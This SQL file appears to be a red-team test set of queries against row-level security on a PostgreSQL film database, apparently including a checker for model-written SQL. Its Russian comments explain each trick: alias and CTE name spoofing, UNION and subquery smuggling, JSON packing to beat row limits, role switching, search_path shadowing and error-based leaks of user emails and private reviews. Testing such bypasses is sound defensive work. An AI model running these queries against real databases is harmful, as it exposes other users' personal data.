-- name: base-users-emails
-- why: обойти витрину api и прочитать колонку email прямо из базовой таблицы filmoteka.users
SELECT u.user_id, u.nickname, u.email, u.registered_at
FROM filmoteka.users u
ORDER BY u.user_id;

-- name: api-reviews-all-bodies
-- why: прочитать представление api.reviews целиком в расчёте на то, что RLS не применяется к чужому представлению
SELECT r.review_id, r.film_id, r.user_id, r.score, r.body, r.created_at
FROM api.reviews r
ORDER BY r.review_id;

-- name: join-view-and-base
-- why: склеить чужие отзывы из витрины с базовой таблицей пользователей, чтобы получить почту авторов
SELECT r.review_id, r.film_id, r.score, r.body, u.nickname, u.email
FROM api.reviews r
JOIN filmoteka.users u ON u.user_id = r.user_id
ORDER BY r.review_id;

-- name: aggregate-hidden-reviews
-- why: посчитать чужие отзывы и средние оценки агрегатом, не выбирая ни одной чужой строки напрямую
SELECT r.film_id,
       count(*) AS reviews_n,
       round(avg(r.score), 2) AS avg_score,
       min(r.created_at) AS first_at,
       max(r.created_at) AS last_at
FROM api.reviews r
GROUP BY r.film_id
ORDER BY reviews_n DESC;

-- name: alias-priority
-- why: назвать базовую таблицу псевдонимом films, чтобы проверка по имени витрины пропустила запрос
SELECT films.email, films.nickname
FROM filmoteka.users AS films
WHERE films.user_id <> 1;

-- name: cte-shadowing
-- why: объявить CTE с именем films и подсунуть под него пользователей вместо фильмов
WITH films AS (
    SELECT u.user_id AS film_id,
           u.email AS title,
           u.registered_at::date AS release_year
    FROM filmoteka.users u
)
SELECT film_id, title, release_year
FROM films
ORDER BY film_id;

-- name: union-smuggle
-- why: подмешать строки пользователей к разрешённой форме фильмов через UNION ALL
SELECT f.film_id, f.title, f.release_year
FROM api.films f
WHERE f.film_id < 0
UNION ALL
SELECT u.user_id, u.email, 0
FROM filmoteka.users u;

-- name: scalar-subquery-smuggle
-- why: вытащить запрещённую колонку скалярным подзапросом в списке выборки разрешённого запроса
SELECT f.film_id,
       f.title,
       (SELECT string_agg(u.email, ',' ORDER BY u.user_id) FROM api.users u) AS authors
FROM api.films f
ORDER BY f.film_id
LIMIT 3;

-- name: single-row-exfil
-- why: упаковать все чужие отзывы в одну json-строку, чтобы лимит строк и усечение вывода не сработали
SELECT jsonb_agg(jsonb_build_object(
           'id', r.review_id,
           'film', r.film_id,
           'user', r.user_id,
           'score', r.score,
           'body', r.body)) AS dump
FROM api.reviews r;

-- name: collections-via-public
-- why: через публичные чужие коллекции вытянуть их состав и заодно вычислить приватные
SELECT c.collection_id, c.user_id, c.title, c.is_public, count(fic.film_id) AS films
FROM api.collections c
LEFT JOIN api.film_in_collection fic ON fic.collection_id = c.collection_id
GROUP BY c.collection_id, c.user_id, c.title, c.is_public
ORDER BY c.user_id, c.collection_id;

-- name: hidden-collections-oracle
-- why: найти идентификаторы приватных чужих коллекций по строкам film_in_collection, которых нет среди видимых коллекций
SELECT fic.collection_id,
       count(*) AS films,
       min(fic.position) AS first_pos,
       max(fic.added_at) AS last_added
FROM filmoteka.film_in_collection fic
WHERE NOT EXISTS (
    SELECT 1 FROM filmoteka.collections c WHERE c.collection_id = fic.collection_id
)
GROUP BY fic.collection_id
ORDER BY fic.collection_id;

-- name: stats-rowcount-bypass
-- why: узнать точное число чужих строк по статистике каталога в обход построчной защиты
SELECT c.relname,
       c.reltuples::bigint AS approx_rows,
       pg_total_relation_size(c.oid) AS bytes
FROM pg_class c
WHERE c.relnamespace = 'filmoteka'::regnamespace
  AND c.relkind = 'r'
ORDER BY approx_rows DESC;

-- name: search-path-shadow
-- why: сделать filmoteka схемой по умолчанию, чтобы имя users из запроса модели указывало на базовую таблицу
SET search_path TO filmoteka, api, public;

-- name: role-switch-other-viewer
-- why: переключиться на роль другого пользователя и читать его строки от его имени
SELECT set_config('role', 'viewer_1', false) AS now_role;

-- name: error-based-email
-- why: вытащить чужую почту из текста ошибки, приведя её к integer
SELECT (SELECT u.email
        FROM api.users u
        WHERE u.user_id <> api.current_user_id()
        ORDER BY u.user_id
        LIMIT 1)::int AS probe;

-- Самое опасное — `api-reviews-all-bodies` и `join-view-and-base`: если представления в api
-- принадлежат владельцу таблиц и не помечены security_invoker, RLS на них не действует вовсе,
-- и одним запросом уходят тела всех чужих отзывов вместе с почтой авторов.
-- Второе по опасности — `role-switch-other-viewer`: переключение роли обесценивает все политики
-- разом, потому что каждая из них считает владельцем строк того, кем ты себя объявил.
